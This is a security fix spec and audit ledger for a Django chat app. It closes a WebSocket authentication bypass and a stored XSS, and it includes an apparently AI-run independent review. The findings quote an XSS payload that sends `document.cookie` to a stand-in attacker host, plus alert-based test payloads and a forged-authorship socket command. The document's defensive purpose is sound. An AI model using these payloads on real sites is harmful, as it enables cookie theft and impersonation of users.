# Fix: Chat WebSocket auth bypass and stored XSS

**Type:** Fix
**Status:** verified
**Branch:** fix/chat-websocket-auth-bypass-and-stored-xss
**Fixes:** F-10, F-11

## The problem

Two P0 findings from `/audit full`, both in the real-time chat feature:

- **F-10 - no authentication or membership check on the chat socket.**
  `ChatConsumer.connect` ([conversation/consumers.py:13-20](../../Puddle/conversation/consumers.py#L13-L20))
  accepts every connection to `ws/chat/<room_name>/` unconditionally - it never
  reads `self.scope["user"]` and never checks that the connecting user is a
  `Conversation.members` row for that `room_name` (a plain numeric PK). Compare
  the HTTP path, which scopes correctly:
  `conversation.views.detail` filters `Conversation.objects.filter(members__in=[request.user.id])`
  behind `@login_required`. The socket bypasses that entirely, so anyone -
  authenticated or not, a member or not - can open a socket to any
  conversation and receive its live messages.
  Worse, `receive` ([conversation/consumers.py:26-49](../../Puddle/conversation/consumers.py#L26-L49))
  takes message authorship from `text_data_json["created_by"]`, a value the
  client fully controls (`detail.html` sends `currentUsername` read from the
  page, but nothing stops a direct WebSocket client from sending any other
  username). If a `User` with that username exists, the server saves and
  broadcasts the message as if they sent it. Anyone who can reach the socket
  can post messages into any conversation under any real user's identity,
  persisted to the database.

- **F-11 - live messages render via `innerHTML` with no escaping.**
  `chatSocket.onmessage` ([conversation/templates/conversation/detail.html:53-72](../../Puddle/conversation/templates/conversation/detail.html#L53-L72))
  builds each incoming message's DOM node with
  `bubbleDiv.innerHTML = \`...${senderUsername}...${message}...\``, unescaped.
  Any conversation member can send message text containing markup (e.g. an
  `onerror` image tag) and it executes in every other participant's browser
  the moment it arrives - stored XSS, exploitable independently of F-10 (a
  real member can attack another real member right now; F-10 just widens who
  can reach it). The server-rendered history path
  (`detail.html:20-33`, `{{ message.content }}`) already auto-escapes
  correctly - only this live-append path is unsafe.

## The fix

Server-side (F-10): reject the connection in `connect()` unless
`self.scope["user"].is_authenticated` and that user is a member of the
`Conversation` identified by `room_name` (close without accepting otherwise).
Stop trusting the client-supplied `created_by` for authorship - derive it from
`self.scope["user"]` in `receive()` and drop `created_by` from the client's
outgoing payload; the server still includes the (now server-derived) username
in its broadcast so the client can keep rendering "is this me" alignment.

Client-side (F-11): replace the `innerHTML` template-literal build in
`chatSocket.onmessage` with DOM construction that treats `message` and
`senderUsername` as text (`textContent`), not markup. No server-side change
needed for this half; escaping is a client-rendering fix only.

Must not break: an existing conversation's HTTP page (`conversation:detail`,
`conversation:new`, `conversation:inbox`) and its already-correct
membership/login checks; the message history render, which already escapes
correctly; the visual "sent by me" vs "sent by them" bubble styling, which
must keep working once authorship comes from the server instead of the
client.

## Build steps

- [x] 1. In `conversation/consumers.py`: in `connect()`, look up
      `self.scope["user"]` and the target `Conversation` (by `room_name`);
      close the connection without accepting if the user is not authenticated
      or is not one of the conversation's `members`. Store the resolved user
      and conversation on `self` for reuse. In `receive()`, drop
      `text_data_json["created_by"]` - use the stored user for
      `save_message`'s `created_by` and for the `created_by` field in the
      `group_send` payload. In `detail.html`, stop sending `created_by` in the
      socket's outgoing JSON (message text only).
      **Done when:** connecting to a conversation's WebSocket as a
      non-member (or logged out) closes immediately instead of accepting; a
      message sent by an actual member is saved and broadcast under that
      member's own identity regardless of what the client payload claims.

- [x] 2. In `conversation/templates/conversation/detail.html`: replace the
      `innerHTML` template-literal build in `chatSocket.onmessage` with
      `textContent` assignments (or `document.createElement` + `.textContent`)
      for the message and sender-name nodes, keeping the existing Tailwind
      classes and "sent by me" layout logic.
      **Done when:** a message whose text contains `<`/`>`/quote characters
      (e.g. `<img src=x onerror=alert(1)>`) displays as literal text in every
      connected participant's chat view instead of being interpreted as HTML.

## Verify

No test runner is configured (`AGENTS.md` Commands has none), so verify
manually against the dev server with two logged-in browser sessions (or one
browser plus a raw WebSocket client for the negative cases):

1. Open a conversation between users A and B as A; send a message as A and
   confirm it still appears correctly for both, attributed to A.
2. As a third user C who is not a member of that conversation (or logged out
   entirely), attempt to open `ws://<host>/ws/chat/<that conversation's
   id>/` directly (browser devtools console or a WebSocket CLI tool) and
   confirm the connection closes immediately rather than receiving traffic.
3. From a member's open connection, send a payload with a forged
   `created_by` for a different real username (devtools console:
   `chatSocket.send(JSON.stringify({message: "x", created_by: "other_user"}))`)
   and confirm the saved/broadcast message is still attributed to the actual
   sender, not the forged name.
4. As a member, send a message containing `<img src=x onerror=alert(1)>` and
   confirm it renders as literal text (no alert) in the recipient's live
   view, then reload the page and confirm the history render also shows it as
   text (already worked before this fix, must still work after).

## Findings

### chat-websocket-auth-bypass-and-stored-xss/F-10 [P0] closed - Chat WebSocket has no authentication or membership check, and trusts a client-supplied username for message identity

**File:** Puddle/conversation/consumers.py:13-20 (`connect`), :26-49 (`receive`), Puddle/conversation/templates/conversation/detail.html:47-51,79-85 (client opens the socket and sends the claimed username)
**Found:** 2026-09-08 by /audit (scope: full; lens: security)
**Why it matters:** `ChatConsumer.connect` accepts every WebSocket connection to
`ws/chat/<room_name>/` unconditionally - it never reads `self.scope["user"]`
and never checks that the connecting user is a `Conversation.members` row for
`room_name` (a conversation's plain numeric primary key). `AllowedHostsOriginValidator`
in `django_project/asgi.py` only restricts the connection's Origin header; it
does not authenticate or authorize the connection. `AuthMiddlewareStack`
populates `scope["user"]` (including `AnonymousUser` when no session cookie is
sent), but the consumer never looks at it. Compare this to the HTTP path,
which correctly scopes access: `conversation.views.detail` filters
`Conversation.objects.filter(members__in=[request.user.id]).get(pk=pk)` behind
`@login_required`. The WebSocket endpoint is separate infrastructure reachable
directly (no browser page, no cookies, no login required) and bypasses that
check entirely. Two concrete consequences, both directly reachable: (1) any
client, authenticated or not, a member of the conversation or not, can open a
socket to any `room_name` and receive every message broadcast into that room
for as long as the connection stays open; (2) `receive` derives message
authorship from `text_data_json["created_by"]` - a value the client fully
controls (`detail.html:48` sends `currentUsername` read straight from the
page, but nothing stops a direct WebSocket client from sending any other
string) - looks that up with `get_user`, and if a `User` with that username
exists, saves a `ConversationMessage` with `created_by` set to that user and
broadcasts it as if they said it. This lets anyone who can reach the socket
(see (1)) post messages into any conversation under the identity of any real
username on the site, persisted to the database, with no relationship to who
is actually connected. Both are exploitable without any tooling beyond a raw
WebSocket client and the numeric conversation ID a member's own inbox already
reveals in its URL.
**Suggested fix:** In `connect`, reject (`await self.close()`) unless
`self.scope["user"].is_authenticated` and that user is a member of
`Conversation.objects.get(id=room_name)` (404/close otherwise); store the
resolved user and conversation on `self` there instead of re-deriving them
per message. In `receive`, use that stored `self.scope["user"]` as the message
author - drop `created_by` from the client payload entirely, both when saving
and when broadcasting (`chat_message` can derive the display name from the
saved `ConversationMessage.created_by`), removing the spoofing vector rather
than re-validating it every message.
**Resolution:** Closed by independent review of `d175fe7..c9e9344`
(`fix/chat-websocket-auth-bypass-and-stored-xss`). Both halves of the defect
are gone. `connect()` (consumers.py:11-30) now reads `self.scope["user"]`,
closes without accepting when `is_authenticated` is false, then resolves the
room through `Conversation.objects.filter(members=user).aget(id=room_name)`
(consumers.py:69-73) and closes when that returns `None`, so a non-member or
anonymous client never reaches `accept()` and never joins the
`chat_<room_name>` group. The membership predicate matches the HTTP path's
`filter(members__in=[request.user.id])` in `conversation.views.detail`, and
the auto-created M2M through table's uniqueness means the filtered `aget`
cannot raise `MultipleObjectsReturned`. `receive()` (consumers.py:36-56) no
longer reads `text_data_json["created_by"]`; both `save_message` and the
`group_send` payload take authorship from the connection's `self.user`, and
the `get_user(username)` lookup plus the module-level `User = get_user_model()`
that made spoofing possible are deleted, so a forged `created_by` in the client
payload is now inert rather than re-validated. `detail.html:98-100` correspondingly
sends message text only. No new defect was introduced on this path:
`self.room_name`/`self.room_group_name` are still assigned before any `close()`,
so the `disconnect()` handler's `group_discard` cannot hit an `AttributeError`
on a rejected connection; `self.conversation` is resolved once at connect
instead of per message, which also removes two queries per message; and the
`\d+` route constraint in `routing.py` keeps a non-numeric `room_name` from
reaching the lookup. Confirmation is static reading plus `python3 -m py_compile`;
there is no test runner or browser harness in this project and Check was not
required for this request, so no runtime negative-case evidence was produced.
The separate question of whether the browser can open the socket at all under
the HTTPS deployment is tracked as F-13, which does not reopen this finding.

### chat-websocket-auth-bypass-and-stored-xss/F-11 [P0] closed - Live chat messages are rendered via `innerHTML` with no escaping, allowing stored XSS through message content

**File:** Puddle/conversation/templates/conversation/detail.html:53-72
**Found:** 2026-09-08 by /audit (scope: full; lens: security)
**Why it matters:** `chatSocket.onmessage` builds each incoming message's DOM
node with `bubbleDiv.innerHTML = \`...${senderUsername}...${message}...\``
(detail.html:67-72). `message` is arbitrary text any conversation member can
type into `message-input` and send with no length or content restriction
(`ConversationMessage.content` is an unconstrained `TextField`); the
server-rendered history (`detail.html:20-33`, Django's `{{ message.content }}`)
auto-escapes correctly, but this live-append path does not. Any member of a
conversation can therefore send a message such as
`<img src=x onerror=fetch('https://attacker.example/'+document.cookie)>` and
it executes in the browser of every other participant currently viewing that
conversation the moment it arrives over the socket - a classic stored XSS,
scoped to the conversation's live view. This does not require F-10 to be
exploitable (a real member can attack another real member of the same
conversation right now), but F-10 widens the attacker pool to anyone who can
reach the socket at all. `senderUsername` is lower-risk here since Django's
default username validator excludes `<`/`>`, but it is interpolated the same
unsafe way and should not be trusted as a precedent for future fields that
lack that validator.
**Suggested fix:** Build the message bubble with DOM APIs that treat content
as text, not markup - `textContent` on the message and username nodes (or
`document.createElement` + `.textContent` assignment) instead of template-
literal `innerHTML`. No server-side change needed; the existing Django
auto-escaping already protects the reload/history path.
**Resolution:** Closed by independent review of `d175fe7..c9e9344`. The
`innerHTML` template literal in `chatSocket.onmessage` is replaced by
`document.createElement` plus `textContent` for both user-controlled values
(`detail.html:73-89`): `nameEl.textContent = senderUsername` and
`contentEl.textContent = message`. `textContent` never parses markup, so an
`<img src=x onerror=...>` payload now appends as literal text. The only
remaining template literals in that handler build `className` strings from the
boolean `isCurrentUser`, which carries no user input, and the existing Tailwind
classes and the "sent by me" layout branch are preserved unchanged. A repo-wide
search for `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, and
`eval(` across `Puddle/**` now returns no matches, so no sibling sink was left
behind, and the server-rendered history path (`detail.html:29`) still relies on
Django auto-escaping. `node --check` on the extracted script block passes.
Confirmation is static: there is no browser harness, so the payload was not
rendered in a live browser.

## Independent review

**Status:** passed
**Target commit:** c9e934445848640c1cc824b230d10d76d6d27f8c
**Base commit:** d175fe72727dc5471dc95fa3bfa4373d5cf675b1
**Base ref:** main
**Spec hash:** d2b37525d4baf5aaa4fb8da42bcd2b0665fbaec409a3a483e34369c73337831a
**Prepared by:** claude
**Builder model:** claude-sonnet-5
**Requested reviewer:** claude
**Requested model:** claude-opus-5
**Requested execution:** automatic
**Requested at:** 2026-09-08T13:04:45Z
**Workflow:** regular
**Check required:** no

**Reviewer adapter:** claude
**Reviewer model:** claude-opus-5
**Reviewer context:** fresh subagent
**Actual execution:** automatic
**Reviewed at:** 2026-09-08T13:09:53Z
**Scope:** current
**Lenses:** quality, security, performance, tests
**Verdict:** passed
**Check result:** not-required

### Commands

- `git rev-parse HEAD`, `git merge-base main HEAD`, `shasum -a 256 blueprint/context/current-feature.md`, `git status --porcelain -uall`: pass (freshness confirmed; only `blueprint/context/review.md` differed from the target)
- `git log`/`git diff d175fe7..c9e9344`: pass (single commit, two source files plus spec and ledger)
- `python3 -m py_compile Puddle/conversation/consumers.py`: pass
- `node --check` on the extracted `detail.html` `<script>` block: pass
- `rg` for `innerHTML|outerHTML|insertAdjacentHTML|document.write|eval\(` across `Puddle/`: pass (no matches)
- `python3 -c "import django"`: unavailable (no virtualenv, Django not importable, so `manage.py check` could not run)
- Project `Verify`, lint, test, security, and performance commands: unavailable (none declared in `AGENTS.md`)

### Evidence

- `Puddle/conversation/consumers.py:11-30` rejects the connection before `accept()` unless `self.scope["user"].is_authenticated`, then unless `Conversation.objects.filter(members=user).aget(id=room_name)` resolves; the predicate matches the HTTP path in `conversation/views.py:72`, and `AuthMiddlewareStack` in `django_project/asgi.py:28` is what populates `scope["user"]`.
- `Puddle/conversation/consumers.py:36-56` derives authorship from `self.user` for both `save_message` and the `group_send` payload; `text_data_json["created_by"]`, the `get_user()` helper, and the module-level `get_user_model()` import are all deleted, and `detail.html:98-100` no longer sends `created_by`.
- `Puddle/conversation/templates/conversation/detail.html:73-89` assigns `senderUsername` and `message` through `textContent` on nodes built with `document.createElement`; the surviving template literals build only `className` strings from the boolean `isCurrentUser`.
- `self.room_name`/`self.room_group_name` are assigned at `consumers.py:12-13` before any `close()`, so `disconnect()`'s `group_discard` cannot raise `AttributeError` on a rejected connection; `routing.py:5` constrains `room_name` to `\d+`.
- Spec "must not break" items verified unchanged: `conversation/views.py` (new/inbox/detail), the auto-escaped history render at `detail.html:29`, and the `isCurrentUser` bubble alignment, which still works now that the username comes from the server.
- Deployment context for F-13: `config/nginx/default.conf.template:12-22` (80 to 443 redirect, `listen 443 ssl`), `settings/prod.py:32` (`SECURE_SSL_REDIRECT`), `settings/base.py:179` (`SESSION_COOKIE_SECURE`), against the hardcoded `ws://` at `detail.html:50`.

### Findings

- F-10 [P0] moved open to closed: both halves of the defect (missing authentication/membership gate and client-supplied authorship) are removed by this delta.
- F-11 [P0] moved open to closed: the `innerHTML` sink is replaced with `textContent` construction and no equivalent sink remains anywhere in `Puddle/`.
- F-13 [P1] unverified added: the socket URL hardcodes `ws://`, so under the HTTPS stack the newly required session cookie cannot reach the socket and live chat would silently stop delivering. Pre-existing line, but this delta removes the behavior that masked it. Does not block per the ledger contract.
- F-14 [P3] added: the two new source comments cite live-ledger IDs (`F-10`, `F-11` in `blueprint/context/findings.md`) that `/complete` archives, renumbers, and eventually reuses.
- F-01 through F-09 and F-12 untouched: this delta does not reach those files, so no status was changed on them.

### Remaining risk

- No runtime evidence exists for any part of this fix. The spec's own Verify section calls for two logged-in browser sessions plus a raw WebSocket client for the negative cases, and none of that could be exercised here: there is no test runner, no browser harness, no `Verify` command, no virtualenv, and Django is not importable, so `manage.py check`/`migrate` and the dev server were all unavailable. Every conclusion about F-10 and F-11 rests on static reading plus `py_compile` and `node --check`.
- `Puddle/conversation/tests.py` remains an empty stub, so the new authorization boundary (the highest-value logic in this fix) has no regression coverage. Testing is opt-in per `coding-standards.md`, so this is a declared gap rather than a finding, but a later `/tests` pass should target `connect()`'s anonymous, non-member, and member cases.
- F-13 is `unverified` precisely because the HTTPS path could not be exercised. The compose 443 listener cannot start from a clean clone either: the nginx template references `/code/Puddle/ssl/alizon.key`, which is not a tracked file (only `alizon.crt` is).
- Membership is checked once at connect and not re-checked per message. No code path removes a member from a conversation today, so this is not currently reachable; it would become reachable if a leave/remove feature is added.
- `receive()` calls `json.loads(text_data)` and `.strip()` on the decoded value without guarding malformed input, so an authenticated member sending non-JSON or a non-string `message` raises inside the consumer and drops their own socket. Self-inflicted only, and the un-guarded `json.loads` is pre-existing, so it was not recorded as a finding.
- Pre-existing debug leftovers in the reviewed file were not ledgered: `console.log` "Debugging line" calls at `detail.html:47,59-60` and the `# Ensure this matches the field name in your model` comment at `consumers.py:79`. None sit in the delta's changed lines.
